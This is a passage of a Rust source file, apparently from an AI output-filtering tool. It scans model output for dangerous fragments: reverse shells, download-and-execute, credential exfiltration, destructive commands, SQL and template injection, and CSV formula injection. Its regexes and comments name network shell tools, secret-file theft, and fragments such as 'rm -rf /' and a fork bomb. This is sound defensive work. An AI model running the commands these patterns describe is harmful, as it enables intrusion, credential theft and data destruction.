//! Dangerous code fragments in model output (docs/05 D96, code part).
//!
//! Whoever runs, pastes or stores model output (a developer at a terminal,
//! an agent with a shell tool, a spreadsheet user, a template engine) is
//! hurt by a handful of well known fragments. This scanner finds them with
//! deterministic patterns. All findings use
//! `Category::Other("dangerous_code")`, the detector id `dlp.code` and rule
//! ids `dlp.code.<category>.<rule>` ([`RULE_IDS`]).
//!
//! # Categories and actions
//!
//! Each of the five categories has its own action
//! (`response_dlp.dangerous_code.<category>`):
//!
//! * `None`: category off (its rules are not even evaluated),
//! * `Alert`: report only (default: models legitimately explain such
//!   commands, e.g. "never run `rm -rf /`"),
//! * `Block`: stop the response like any other DLP block,
//! * `Redact`: replace the matched fragment with
//!   `[removed: dangerous <category>]`. Matches never contain a newline,
//!   a Markdown fence or a closing quote / backtick that is not part of the
//!   fragment, so the surrounding text (code fences, inline code, quotes)
//!   stays well formed. Only multi-line SQL statements without `WHERE` span
//!   lines (up to, never including, their terminator).
//!
//! Severity is derived by the core from `method` and `score`
//! (`shield_core::severity_for`): **high** rules (reverse / bind shells,
//! download-and-execute, encoded execution, credential exfiltration, JNDI,
//! DDE) are `Method::Deterministic` with score 0.95, so a block is `High`;
//! **medium** rules are reported as `Method::Probabilistic` with score 0.7
//! (context dependent: they also occur in tutorials), so a block is
//! `Medium`.
//!
//! # Rules
//!
//! * `shell`: reverse / bind shells (`bash -i >& /dev/tcp/`, `nc -e`,
//!   `mkfifo ... nc`, `socat ... exec:`, python / php / perl one-liners,
//!   PowerShell `TCPClient`); download-and-execute (`curl|wget ... | sh`,
//!   `iwr ... | iex`, `IEX (New-Object Net.WebClient).DownloadString`,
//!   `sh <(curl ...)`) **only when the URL is a raw IP, plain `http://` or a
//!   paste / short-link host** (loopback is exempt, so
//!   `curl -fsSL https://get.docker.com | sh` is not flagged); always:
//!   `base64 -d | sh`, `powershell -enc`, `certutil -urlcache -f`,
//!   `mshta http`, `regsvr32 /i:http`; destructive commands; disabling
//!   security tooling; credential files piped to the network; history
//!   wiping; miners.
//! * `sql`: `DROP DATABASE|SCHEMA|TABLE`, `TRUNCATE TABLE`, `xp_cmdshell`,
//!   `sp_OACreate`, `INTO OUTFILE|DUMPFILE`, `LOAD_FILE(`,
//!   `COPY ... PROGRAM`, `DELETE FROM` / `UPDATE ... SET` without `WHERE` in
//!   the same statement, injection payloads.
//! * `path`: `../` x3 (also `..\`, `%2e%2e%2f`, `..%2f`, `....//`) followed
//!   by a sensitive file, and the absolute sensitive paths (`/etc/shadow`,
//!   `/proc/self/environ`, the `SAM` hive).
//! * `template`: Jinja / Twig style `{{ ... }}` and `{% ... %}` payloads,
//!   Log4Shell `${jndi:` (also the `${${lower:j}ndi:` / `${${::-j}...`
//!   obfuscations: nested lookups are evaluated), ERB / JSP `<%= ... %>`,
//!   Spring / OGNL, Freemarker `Execute`, Velocity `$class.inspect(`.
//! * `csv_formula`: formula injection in CSV / TSV text (see below).
//!
//! # Decisions
//!
//! * **`DROP TABLE`** is flagged also with `IF EXISTS` (same blast radius),
//!   except for the idempotent setup / migration form: temporary tables
//!   (`TEMPORARY`, names starting `tmp` / `temp` / `#`) and
//!   `DROP TABLE [IF EXISTS] x; CREATE TABLE x ...` (the same table is
//!   created again within 160 chars). `TRUNCATE TABLE` exempts temporary
//!   names only. `DROP DATABASE|SCHEMA` is always flagged.
//! * **`DELETE FROM t` / `UPDATE t SET c = ...` without `WHERE`**: the
//!   statement runs to `;`, a blank line, a backtick or an unbalanced `)`
//!   (end of the enclosing call). It is flagged only when no `WHERE`
//!   occurs in it; a statement longer than 120 chars is not flagged. For
//!   `DELETE` the table name must be followed by a statement end (`;`, end
//!   of line, `)`, quote, backtick, `--` or `LIMIT|ORDER|USING|RETURNING`)
//!   so that "delete from the list" is prose, not SQL.
//! * **CSV**: text is CSV / TSV looking when the line of the cell and its
//!   previous or next line have the same (>= 1) count of `,` (or tab)
//!   outside quotes and parentheses, or when the cell is inside a
//!   ```` ```csv ```` / ```` ```tsv ```` fence that opens within the
//!   look-behind. A cell is flagged when it starts with `=`, `+`, `-`, `@`
//!   (after optional spaces / tab / CR / opening quote), the next char is not
//!   a space, and a dangerous function follows without whitespace or comma
//!   in between (`=cmd|`, `=DDE(`, `-2+3+cmd|`, `=HYPERLINK(`,
//!   `=IMPORTXML(`...). `=SUM(A1:A3)` is not flagged. The redacted span
//!   runs to the end of the cell.
//! * Loopback hosts (`localhost`, `127.x`, `::1`) never make a download
//!   risky.
//!
//! # Streaming
//!
//! Results do not depend on chunking. The scanner asks the engine for a
//! hold-back of [`HOLDBACK`] chars and every pattern is capped so that a
//! match (including the text its decision depends on) is shorter than
//! [`SPAN_CAP`] bytes; e.g. `python -c '...socket...subprocess'` looks at
//! at most 90 chars per gap, an encoded PowerShell payload at most 120
//! base64 chars (a longer tail stays unredacted), a `{{ ... }}` body at most
//! 150 chars. Constructs longer than that are not detected (and are not held
//! back). Decisions that need text after the match (`rm -rf /` must not be
//! followed by a path character, `iptables -F` looks 160 chars around for a
//! `-P ... ACCEPT` policy, a CSV cell needs its neighbouring lines, a SQL
//! statement needs its end) report a `reach` beyond the buffer, so the
//! engine keeps the text until the decision is final. A CSV cell whose
//! context is still open is held for at most 400 bytes. The look-behind
//! context is 512 chars (CSV fence / previous line).
//!
//! # Cost
//!
//! One Aho-Corasick pass (ASCII case-insensitive, about 150 literal
//! triggers such as `/dev/tcp`, `base64`, `iex`, `{{`, `${`, `<%`, `drop `,
//! `xp_`, `../`, `..\`, `=cmd|`) over the held text selects the rules to
//! run, so an ordinary chat response runs no regex at all. Regexes are
//! compiled once per process.

use std::sync::OnceLock;

use aho_corasick::{AhoCorasick, AhoCorasickKind, MatchKind};
use regex::{Captures, Regex};
use shield_config::{DangerousCodeConfig, DlpAction};
use shield_core::{Category, Finding, InspectCtx, Method};

use crate::engine::{Act, Hit, Scan, ScanFactory, Scanner};
use crate::util::{look_back, new_regex};

pub const DETECTOR: &str = "dlp.code";
/// `Category::Other` payload of every finding.
pub const CATEGORY: &str = "dangerous_code";

/// Hold-back requested from the engine (chars).
pub const HOLDBACK: usize = 256;
/// Upper bound of a reported span in bytes (always below [`HOLDBACK`]).
pub const SPAN_CAP: usize = 240;
/// Look-behind kept for CSV fences / previous lines (chars).
const CONTEXT: usize = 512;
/// Text around a match that some decisions depend on (bytes).
const LOOK: usize = 160;
/// Longest SQL statement tail scanned for `WHERE` (bytes).
const STMT_CAP: usize = 120;
/// Longest CSV line / cell context that is waited for (bytes).
const CSV_LINE_CAP: usize = 400;
/// Longest CSV cell (bytes).
const CSV_CELL_CAP: usize = 200;
/// Longest `${...}` lookup expression (bytes).
const JNDI_CAP: usize = 200;

const SCORE_HIGH: f32 = 0.95;
const SCORE_MEDIUM: f32 = 0.7;

/// Every rule id this module can report.
pub const RULE_IDS: &[&str] = &[
    "dlp.code.shell.reverse_bash_tcp",
    "dlp.code.shell.reverse_fd_tcp",
    "dlp.code.shell.reverse_nc_exec",
    "dlp.code.shell.reverse_mkfifo_nc",
    "dlp.code.shell.reverse_socat",
    "dlp.code.shell.reverse_python",
    "dlp.code.shell.reverse_php",
    "dlp.code.shell.reverse_perl",
    "dlp.code.shell.reverse_powershell",
    "dlp.code.shell.download_exec",
    "dlp.code.shell.encoded_base64_exec",
    "dlp.code.shell.encoded_powershell",
    "dlp.code.shell.certutil_urlcache",
    "dlp.code.shell.mshta_url",
    "dlp.code.shell.regsvr32_url",
    "dlp.code.shell.rm_rf_root",
    "dlp.code.shell.rm_no_preserve_root",
    "dlp.code.shell.mkfs",
    "dlp.code.shell.dd_device",
    "dlp.code.shell.redirect_device",
    "dlp.code.shell.fork_bomb",
    "dlp.code.shell.chmod_root",
    "dlp.code.shell.format_drive",
    "dlp.code.shell.del_drive",
    "dlp.code.shell.remove_item_drive",
    "dlp.code.shell.setenforce",
    "dlp.code.shell.ufw_disable",
    "dlp.code.shell.iptables_flush",
    "dlp.code.shell.stop_security_service",
    "dlp.code.shell.defender_disable",
    "dlp.code.shell.netsh_firewall_off",
    "dlp.code.shell.auditctl_off",
    "dlp.code.shell.credential_exfil",
    "dlp.code.shell.history_wipe",
    "dlp.code.shell.miner",
    "dlp.code.sql.drop_database",
    "dlp.code.sql.drop_table",
    "dlp.code.sql.truncate_table",
    "dlp.code.sql.xp_cmdshell",
    "dlp.code.sql.sp_oacreate",
    "dlp.code.sql.into_outfile",
    "dlp.code.sql.load_file",
    "dlp.code.sql.copy_program",
    "dlp.code.sql.delete_no_where",
    "dlp.code.sql.update_no_where",
    "dlp.code.sql.sqli_or_true",
    "dlp.code.sql.sqli_union",
    "dlp.code.sql.sqli_shutdown",
    "dlp.code.sql.sqli_waitfor",
    "dlp.code.sql.sqli_sleep",
    "dlp.code.path.traversal",
    "dlp.code.path.absolute_sensitive",
    "dlp.code.template.ssti_jinja",
    "dlp.code.template.ssti_block",
    "dlp.code.template.jndi",
    "dlp.code.template.erb_jsp",
    "dlp.code.template.el_runtime",
    "dlp.code.template.el_forname",
    "dlp.code.template.freemarker_exec",
    "dlp.code.template.velocity_inspect",
    "dlp.code.csv_formula.dde",
    "dlp.code.csv_formula.function",
];

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Cat {
    Shell,
    Sql,
    Path,
    Template,
    CsvFormula,
}

impl Cat {
    fn key(self) -> &'static str {
        match self {
            Cat::Shell => "shell",
            Cat::Sql => "sql",
            Cat::Path => "path",
            Cat::Template => "template",
            Cat::CsvFormula => "csv_formula",
        }
    }
    fn idx(self) -> usize {
        self as usize
    }
}

/// Scan state shared with checks.
struct Cx<'a> {
    buf: &'a str,
    final_: bool,
}

/// A check accepted a match.
#[derive(Default)]
struct Accept {
    /// End of the text the decision depended on (0 = the match end).
    reach: usize,
    /// Replaces the end of the reported span.
    end: Option<usize>,
}

type Check = fn(&Cx<'_>, &Captures<'_>) -> Option<Accept>;
type Func = fn(&Cx<'_>, usize, &Rule, &mut Vec<Cand>);

enum Matcher {
    /// Regex; the span is capture group `group`.
    Re {
        re: Regex,
        group: usize,
        check: Option<Check>,
    },
    Func(Func),
}

struct Rule {
    id: &'static str,
    cat: Cat,
    high: bool,
    what: &'static str,
    /// Evidence is just `what` (no excerpt of the match).
    quiet: bool,
    triggers: Vec<String>,
    m: Matcher,
}

/// A match before the action is applied.
struct Cand {
    id: &'static str,
    cat: Cat,
    high: bool,
    what: &'static str,
    quiet: bool,
    start: usize,
    end: usize,
    reach: usize,
}

impl Rule {
    fn cand(&self, start: usize, end: usize, reach: usize) -> Cand {
        Cand {
            id: self.id,
            cat: self.cat,
            high: self.high,
            what: self.what,
            quiet: self.quiet,
            start,
            end,
            reach: reach.max(end),
        }
    }

    fn check(mut self, c: Check) -> Self {
        if let Matcher::Re { check, .. } = &mut self.m {
            *check = Some(c);
        }
        self
    }

    fn quiet(mut self) -> Self {
        self.quiet = true;
        self
    }

    fn trig(mut self, t: impl IntoIterator<Item = String>) -> Self {
        self.triggers.extend(t);
        self
    }

    fn run(&self, cx: &Cx<'_>, from: usize, out: &mut Vec<Cand>) {
        let (re, group, check) = match &self.m {
            Matcher::Func(f) => return f(cx, from, self, out),
            Matcher::Re { re, group, check } => (re, *group, check),
        };
        let buf = cx.buf;
        let mut pos = from;
        while pos <= buf.len() {
            let Some(c) = re.captures_at(buf, pos) else {
                break;
            };
            let Some(whole) = c.get(0) else { break };
            let core = c.get(group).unwrap_or(whole);
            let step =
                whole.start() + buf[whole.start()..].chars().next().map_or(1, char::len_utf8);
            let acc = match check {
                Some(f) => f(cx, &c),
                None => Some(Accept::default()),
            };
            match acc {
                Some(a) if core.start() >= from && core.start() < core.end() => {
                    let mut end = a.end.unwrap_or(core.end()).max(core.start() + 1);
                    if end - core.start() > SPAN_CAP {
                        end = floor_boundary(buf, core.start() + SPAN_CAP);
                    }
                    end = trim_closer(buf, core.start(), end);
                    let reach = a.reach.max(whole.end());
                    out.push(self.cand(core.start(), end, reach));
                    pos = end.max(step);
                }
                _ => pos = step,
            }
        }
    }
}

/// A closing backtick / double quote / bracket at the end of a match that
/// has no opener inside the match belongs to the surrounding text (inline
/// code, a JSON string, `[...]`): leave it out so a redaction stays valid.
fn trim_closer(buf: &str, start: usize, end: usize) -> usize {
    let t = &buf[start..end];
    let (open, close) = match t.chars().next_back() {
        Some('`') => ('`', '`'),
        Some('"') => ('"', '"'),
        Some(']') => ('[', ']'),
        _ => return end,
    };
    let opens = t.chars().filter(|c| *c == open).count();
    let closes = t.chars().filter(|c| *c == close).count();
    let unbalanced = if open == close {
        opens % 2 == 1
    } else {
        closes > opens
    };
    if unbalanced && end - start > 1 {
        end - 1
    } else {
        end
    }
}

fn floor_boundary(s: &str, mut i: usize) -> usize {
    i = i.min(s.len());
    while !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

// ---------------------------------------------------------------------------
// rule table

/// Expands the shared sub-patterns.
fn expand(p: &str) -> String {
    p.replace("@SH@", r"(?:ba|z|da|k|a)?sh")
        .replace("@TERM@", r##"(?:[\s;&|)"'`]|$)"##)
        .replace(
            "@SENS@",
            r"\.ssh/id_[a-z0-9_]*(?:\.pub)?|\.ssh/?|/etc/shadow|\.aws/credentials|\.kube/config|\.docker/config\.json|\.git-credentials|\.netrc",
        )
        .replace(
            "@QPFX@",
            r##"(?:[`"\[]?[\w$#]{1,40}[`"\]]?\.){0,2}"##,
        )
        .replace("@DEV@", r"(?:sd|nvme|hd|xvd|vd|disk|rdisk|mmcblk)")
}

fn rule(
    id: &'static str,
    cat: Cat,
    high: bool,
    what: &'static str,
    triggers: &[&str],
    pat: &str,
) -> Rule {
    let full = format!("(?i){}", expand(pat));
    let re = new_regex(&full).unwrap_or_else(|e| panic!("bad regex for {id}: {e}"));
    Rule {
        id,
        cat,
        high,
        what,
        quiet: false,
        triggers: triggers.iter().map(|s| (*s).to_string()).collect(),
        m: Matcher::Re {
            re,
            group: 1,
            check: None,
        },
    }
}

fn func_rule(
    id: &'static str,
    cat: Cat,
    high: bool,
    what: &'static str,
    triggers: &[&str],
    f: Func,
) -> Rule {
    Rule {
        id,
        cat,
        high,
        what,
        quiet: false,
        triggers: triggers.iter().map(|s| (*s).to_string()).collect(),
        m: Matcher::Func(f),
    }
}

macro_rules! r {
    ($id:literal, $cat:ident, $high:expr, $what:literal, [$($t:literal),* $(,)?], $pat:expr) => {
        rule(
            concat!("dlp.code.", $id),
            Cat::$cat,
            $high,
            $what,
            &[$($t),*],
            $pat,
        )
    };
}

struct Rules {
    list: Vec<Rule>,
    ac: AhoCorasick,
    pat_bits: Vec<u128>,
}

impl Rules {
    fn build() -> Self {
        let list = build_rules();
        assert!(list.len() <= 128, "trigger bitset is 128 bits");
        let mut pats: Vec<String> = Vec::new();
        let mut bits: Vec<u128> = Vec::new();
        for (i, r) in list.iter().enumerate() {
            assert!(!r.triggers.is_empty(), "rule {} has no trigger", r.id);
            for t in &r.triggers {
                let t = t.to_ascii_lowercase();
                match pats.iter().position(|p| *p == t) {
                    Some(k) => bits[k] |= 1u128 << i,
                    None => {
                        pats.push(t);
                        bits.push(1u128 << i);
                    }
                }
            }
        }
        let ac = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .match_kind(MatchKind::Standard)
            .kind(Some(AhoCorasickKind::DFA))
            .build(&pats)
            .expect("trigger automaton");
        Self {
            list,
            ac,
            pat_bits: bits,
        }
    }

    /// Rules (bit set) with at least one trigger in `hay`.
    fn prefilter(&self, hay: &str, enabled: u128) -> u128 {
        let mut m = 0u128;
        for mt in self.ac.find_overlapping_iter(hay) {
            m |= self.pat_bits[mt.pattern().as_usize()];
            if m & enabled == enabled {
                break;
            }
        }
        m & enabled
    }
}

fn rules() -> &'static Rules {
    static R: OnceLock<Rules> = OnceLock::new();
    R.get_or_init(Rules::build)
}

#[allow(clippy::too_many_lines)]
fn build_rules() -> Vec<Rule> {
    let drive_triggers = (b'a'..=b'z').map(|c| format!("format {}:", c as char));
    vec![
        // ---- shell: reverse / bind shells
        r!(
            "shell.reverse_bash_tcp",
            Shell,
            true,
            "reverse shell via /dev/tcp",
            ["/dev/tcp", "/dev/udp"],
            r##"\b(@SH@\s+(?:-[a-z]+\s+)*?-i\s+(?:\d?>&?|&>|\d?<>)\s*/dev/(?:tcp|udp)/[^\s'"]{1,80}(?:\s+\d?[<>]&\d+){0,3})"##
        ),
        r!(
            "shell.reverse_fd_tcp",
            Shell,
            true,
            "reverse shell via fd on /dev/tcp",
            ["/dev/tcp", "/dev/udp"],
            r##"\b(exec\s+\d+<>\s*/dev/(?:tcp|udp)/[^\s;'"]{1,80}[^\n]{0,100}?(?:\bsh\b|\bbash\b|\$line|/bin/\w*sh\b))"##
        ),
        r!(
            "shell.reverse_nc_exec",
            Shell,
            true,
            "netcat executes a shell",
            ["nc ", "ncat", "netcat"],
            r##"\b((?:nc|ncat|netcat)(?:\.exe|\.traditional|\.openbsd)?\b[^\n|;&]{0,80}?\s(?:-[a-z]*[ec][a-z]*|--(?:exec|sh-exec))\s+["']?(?:/[\w/.-]*?/)?(?:@SH@|c|cmd(?:\.exe)?|powershell(?:\.exe)?)\b)"##
        ),
        r!(
            "shell.reverse_mkfifo_nc",
            Shell,
            true,
            "mkfifo + netcat shell",
            ["mkfifo"],
            r"\b(mkfifo\s+\S{1,60}[^\n]{0,100}?\b(?:nc|ncat|netcat)\b[^\n|;&]{0,40})"
        ),
        r!(
            "shell.reverse_socat",
            Shell,
            true,
            "socat executes a shell",
            ["socat"],
            r##"\b(socat\b[^\n]{0,100}?\b(?:exec|system):\s*["']?(?:[\w/.-]*/)?(?:@SH@|cmd(?:\.exe)?|powershell|python[23]?|perl)\b)"##
        ),
        r!(
            "shell.reverse_python",
            Shell,
            true,
            "python socket shell",
            ["python"],
            r##"\b(python[23]?(?:\.\d+)?\s+-c\s+["'][^\n]{0,90}?socket[^\n]{0,90}?(?:subprocess|pty\.spawn|os\.dup2|/bin/(?:ba)?sh))"##
        ),
        r!(
            "shell.reverse_php",
            Shell,
            true,
            "php fsockopen shell",
            ["fsockopen"],
            r##"\b(php\s+-r\s+["'][^\n]{0,120}?fsockopen\s*\([^\n]{0,60})"##
        ),
        r!(
            "shell.reverse_perl",
            Shell,
            true,
            "perl socket shell",
            ["perl "],
            r##"\b(perl\s+-e\s+["'][^\n]{0,150}?socket[^\n]{0,50})"##
        ),
        r!(
            "shell.reverse_powershell",
            Shell,
            true,
            "PowerShell TCPClient shell",
            ["tcpclient"],
            r"\b((?:new-object\s+)?\[?(?:system\.)?net\.sockets\.tcpclient\b[^\n]{0,120}?\.getstream\s*\()"
        ),
        // ---- shell: download and execute (URL must be risky)
        r!(
            "shell.download_exec",
            Shell,
            true,
            "download piped to an interpreter",
            ["curl", "wget"],
            r"\b((?:curl|wget)\b[^\n|]{0,150}?\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:@SH@|python[23]?|perl|ruby|node)\b)"
        )
        .check(chk_url),
        r!(
            "shell.download_exec",
            Shell,
            true,
            "download executed in place",
            ["curl", "wget"],
            r##"\b((?:@SH@|source|eval)\s+(?:-c\s+)?["']?(?:<\(|\$\()\s*(?:curl|wget)\b[^\n)]{0,150}\)?)"##
        )
        .check(chk_url),
        r!(
            "shell.download_exec",
            Shell,
            true,
            "PowerShell download piped to iex",
            ["iex", "invoke-expression"],
            r"\b((?:iwr|irm|invoke-webrequest|invoke-restmethod)\b[^\n|]{0,150}?\|\s*(?:iex|invoke-expression)\b)"
        )
        .check(chk_url),
        r!(
            "shell.download_exec",
            Shell,
            true,
            "iex of a download",
            ["iex", "invoke-expression"],
            r"\b((?:iex|invoke-expression)\b[^\n]{0,30}?(?:new-object\s+(?:system\.)?net\.webclient|\b(?:iwr|irm|invoke-webrequest|invoke-restmethod)\b)[^\n]{0,130})"
        )
        .check(chk_url),
        r!(
            "shell.download_exec",
            Shell,
            true,
            "WebClient download piped to iex",
            ["iex", "invoke-expression"],
            r"\b(new-object\s+(?:system\.)?net\.webclient\s*\)?[^\n|]{0,30}?\.download(?:string|data)\s*\([^\n|]{0,100}?\)\s*\|\s*(?:iex|invoke-expression)\b)"
        )
        .check(chk_url),
        // ---- shell: always flagged
        r!(
            "shell.encoded_base64_exec",
            Shell,
            true,
            "base64 payload piped to an interpreter",
            ["base64"],
            r"\b((?:(?:echo|printf)\s+[^\n|]{0,100}\|\s*)?base64\s+(?:-d|--decode)\b[^\n|]{0,60}\|\s*(?:sudo\s+)?(?:@SH@|python[23]?|perl|ruby)\b)"
        )
        .quiet(),
        r!(
            "shell.encoded_powershell",
            Shell,
            true,
            "powershell -EncodedCommand",
            ["powershell", "pwsh"],
            r"\b((?:powershell|pwsh)(?:\.exe)?\b[^\n|;]{0,60}?\s-(e[a-z]{0,13})\s+[A-Za-z0-9+/=]{16,120})"
        )
        .check(chk_ps_enc)
        .quiet(),
        r!(
            "shell.certutil_urlcache",
            Shell,
            true,
            "certutil download",
            ["certutil"],
            r"\b(certutil(?:\.exe)?\b[^\n]{0,50}?-urlcache\b[^\n]{0,60}?(?:\s-f\b|https?://\S{0,60}))"
        ),
        r!(
            "shell.mshta_url",
            Shell,
            true,
            "mshta remote script",
            ["mshta"],
            r##"\b(mshta(?:\.exe)?\s+["']?(?:https?:|vbscript:|javascript:)[^\s'"]{0,150})"##
        ),
        r!(
            "shell.regsvr32_url",
            Shell,
            true,
            "regsvr32 remote scriptlet",
            ["regsvr32"],
            r##"\b(regsvr32(?:\.exe)?\b[^\n]{0,60}?/i:\s*["']?https?://[^\s'"]{0,120})"##
        ),
        // ---- shell: destructive
        r!(
            "shell.rm_rf_root",
            Shell,
            false,
            "recursive delete of /, ~ or $HOME",
            ["rm -"],
            r##"\b(rm\s+((?:(?:-[a-z]+|--[a-z-]*)\s+)+)["']?(?:/\*?|~/?\*?|\$home/?\*?|\$\{home\}/?\*?)["']?)@TERM@"##
        )
        .check(chk_rm),
        r!(
            "shell.rm_no_preserve_root",
            Shell,
            false,
            "rm --no-preserve-root",
            ["--no-preserve-root"],
            r"\b(rm\b[^\n;&|]{0,60}?--no-preserve-root)"
        ),
        r!(
            "shell.mkfs",
            Shell,
            false,
            "mkfs on a device",
            ["mkfs"],
            r"\b(mkfs(?:\.[a-z0-9]+)?\b[^\n;&|]{0,50}?\s/dev/([a-z0-9/_-]+))"
        )
        .check(chk_mkfs),
        r!(
            "shell.dd_device",
            Shell,
            false,
            "dd onto a block device",
            ["of=/dev/"],
            r"\b(dd\b[^\n;&|]{0,80}?\bof=/dev/@DEV@[a-z0-9/]*)"
        ),
        r!(
            "shell.redirect_device",
            Shell,
            false,
            "redirect onto a block device",
            ["/dev/"],
            r"(>\s*/dev/@DEV@[a-z0-9]*)"
        )
        .check(chk_redirect),
        r!(
            "shell.fork_bomb",
            Shell,
            false,
            "fork bomb",
            [":()"],
            r"(:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:)"
        ),
        r!(
            "shell.chmod_root",
            Shell,
            false,
            "chmod -R 777 /",
            ["chmod"],
            r##"\b(chmod\s+(?:-[a-z]*r[a-z]*|--recursive)\s+(?:0?777|a\+rwx|ugo\+rwx)\s+["']?/\*?["']?)@TERM@"##
        ),
        r!(
            "shell.format_drive",
            Shell,
            false,
            "format of a drive",
            ["format a:"],
            r##"\b(format(?:\.com)?\s+[a-z]:)(?:\s*/[a-z]|[ \t]*(?:\r?\n|$|[;&|`"')]))"##
        )
        .trig(drive_triggers),
        r!(
            "shell.del_drive",
            Shell,
            false,
            "recursive delete of a drive root",
            [":\\"],
            r##"\b((?:del|erase|rd|rmdir)\s+(?:/[a-z]\s+)+["']?[a-z]:\\(?:\*(?:\.\*)?)?["']?)@TERM@"##
        ),
        r!(
            "shell.remove_item_drive",
            Shell,
            false,
            "Remove-Item -Recurse -Force on a drive root",
            ["remove-item"],
            r"\b(remove-item\b[^\n;|&]{0,100})"
        )
        .check(chk_remove_item),
        // ---- shell: disabling security
        r!(
            "shell.setenforce",
            Shell,
            false,
            "SELinux disabled",
            ["setenforce"],
            r"\b(setenforce\s+(?:0|permissive))\b"
        ),
        r!(
            "shell.ufw_disable",
            Shell,
            false,
            "ufw disabled",
            ["ufw"],
            r"\b(ufw\s+(?:--force\s+)?disable)\b"
        ),
        r!(
            "shell.iptables_flush",
            Shell,
            false,
            "iptables flushed with ACCEPT policy",
            ["iptables", "ip6tables"],
            r"\b(ip6?tables\s+(?:-t\s+\w+\s+)?(?:-F|--flush)\b)"
        )
        .check(chk_iptables),
        r!(
            "shell.stop_security_service",
            Shell,
            false,
            "security service stopped",
            ["firewalld", "apparmor", "auditd"],
            r"\b(systemctl\s+(?:--?\w+\s+)*(?:stop|disable|mask)\s+(?:--?\w+\s+)*(?:[\w@.-]+\s+)*?(?:firewalld|apparmor|auditd)(?:\.service)?)\b"
        ),
        r!(
            "shell.stop_security_service",
            Shell,
            false,
            "security service stopped",
            ["firewalld", "apparmor", "auditd"],
            r"\b(service\s+(?:firewalld|apparmor|auditd)\s+stop)\b"
        ),
        r!(
            "shell.defender_disable",
            Shell,
            false,
            "Windows Defender disabled",
            ["mppreference"],
            r"\b(set-mppreference\b[^\n;|]{0,100}?-disable\w+(?:\s+|:|=)\s*(?:\$true|1)\b)"
        ),
        r!(
            "shell.netsh_firewall_off",
            Shell,
            false,
            "Windows firewall off",
            ["netsh"],
            r"\b(netsh\s+(?:advfirewall\s+set\s+\w+\s+state\s+off|firewall\s+set\s+opmode\s+(?:mode=)?disable))\b"
        ),
        r!(
            "shell.auditctl_off",
            Shell,
            false,
            "auditing disabled",
            ["auditctl"],
            r"\b(auditctl\s+-e\s*0)\b"
        ),
        // ---- shell: credential theft, history, miners
        r!(
            "shell.credential_exfil",
            Shell,
            true,
            "credential file piped to the network",
            [
                ".ssh",
                "/etc/shadow",
                ".aws/credentials",
                ".kube/config",
                "docker/config.json",
                ".git-credentials",
                ".netrc"
            ],
            r"\b((?:cat|tar|base64|zip|gzip|head|tail|xxd)\b[^\n|]{0,70}?(@SENS@)[^\n|]{0,30}\|[^\n|]{0,30}?\b(?:curl|wget|nc|ncat|netcat|socat)\b[^\n]{0,40})"
        )
        .check(chk_cred),
        r!(
            "shell.credential_exfil",
            Shell,
            true,
            "credential file uploaded",
            [
                ".ssh",
                "/etc/shadow",
                ".aws/credentials",
                ".kube/config",
                "docker/config.json",
                ".git-credentials",
                ".netrc"
            ],
            r##"\b((?:curl|wget)\b[^\n]{0,100}?(?:@|--post-file[=\s]\s*|--upload-file\s+|-T\s+)["']?\S{0,30}?(@SENS@)\S{0,20})"##
        )
        .check(chk_cred),
        r!(
            "shell.history_wipe",
            Shell,
            false,
            "shell history wiped",
            ["history -c", "histfile", "_history"],
            r"\b(history\s+-c|unset\s+histfile|histfile=/dev/null|shred\b[^\n;&|]{0,40}?\.(?:bash|zsh)_history|cat\s+/dev/null\s*>\s*\S{0,40}_history)\b"
        ),
        r!(
            "shell.miner",
            Shell,
            false,
            "crypto miner",
            ["xmrig", "stratum+"],
            r##"\b(xmrig\b|stratum\+(?:tcp|ssl|tls)://[^\s'"]{0,100})"##
        ),
        // ---- sql
        r!(
            "sql.drop_database",
            Sql,
            false,
            "DROP DATABASE / SCHEMA",
            ["drop "],
            r##"\b(drop\s+(?:database|schema)\s+(?:if\s+exists\s+)?[\w`"\[\].$-]{1,60})"##
        ),
        r!(
            "sql.drop_table",
            Sql,
            false,
            "DROP TABLE",
            ["drop "],
            r"\b(drop\s+(temporary\s+)?table\s+(?:if\s+exists\s+)?@QPFX@[`\x22\[]?([\w$#]{1,40})[`\x22\]]?)"
        )
        .check(chk_drop_table),
        r!(
            "sql.truncate_table",
            Sql,
            false,
            "TRUNCATE TABLE",
            ["truncate"],
            r"\b(truncate\s+table\s+(?:only\s+)?@QPFX@[`\x22\[]?([\w$#]{1,40})[`\x22\]]?)"
        )
        .check(chk_truncate),
        r!(
            "sql.xp_cmdshell",
            Sql,
            false,
            "xp_cmdshell",
            ["xp_cmdshell"],
            r"\b(xp_cmdshell)\b"
        ),
        r!(
            "sql.sp_oacreate",
            Sql,
            false,
            "sp_OACreate",
            ["sp_oacreate"],
            r"\b(sp_oacreate)\b"
        ),
        r!(
            "sql.into_outfile",
            Sql,
            false,
            "INTO OUTFILE / DUMPFILE",
            ["outfile", "dumpfile"],
            r##"\b(into\s+(?:out|dump)file\s+['"][^'"\n]{1,80}['"]?)"##
        ),
        r!(
            "sql.load_file",
            Sql,
            false,
            "LOAD_FILE()",
            ["load_file"],
            r"\b(load_file\s*\([^)\n]{0,100}\)?)"
        ),
        r!(
            "sql.copy_program",
            Sql,
            false,
            "COPY ... PROGRAM",
            ["program"],
            r"\b(copy\b[^\n;]{0,100}?\b(?:from|to)\s+program\b[^\n;]{0,60})"
        ),
        r!(
            "sql.delete_no_where",
            Sql,
            false,
            "DELETE without WHERE",
            ["delete"],
            r"\b(delete\s+from\s+(?:only\s+)?@QPFX@[`\x22\[]?[\w$#]{1,40}[`\x22\]]?)"
        )
        .check(chk_delete),
        r!(
            "sql.update_no_where",
            Sql,
            false,
            "UPDATE without WHERE",
            ["update"],
            r"\b(update\s+(?:only\s+)?@QPFX@[`\x22\[]?[\w$#]{1,40}[`\x22\]]?\s+set\s+[`\x22\[]?[\w$#.]{1,40}[`\x22\]]?\s*=)"
        )
        .check(chk_update),
        r!(
            "sql.sqli_or_true",
            Sql,
            false,
            "SQL injection: always-true condition",
            ["' or", "'or", "\" or", "\"or"],
            r##"(['"]\s*or\s+(?:'([^'\s]{1,12})'\s*=\s*'([^'\s]{1,12})'?|"([^"\s]{1,12})"\s*=\s*"([^"\s]{1,12})"?|(\d{1,6})\s*=\s*(\d{1,6})\b)(?:\s*(?:--|#|/\*))?)"##
        )
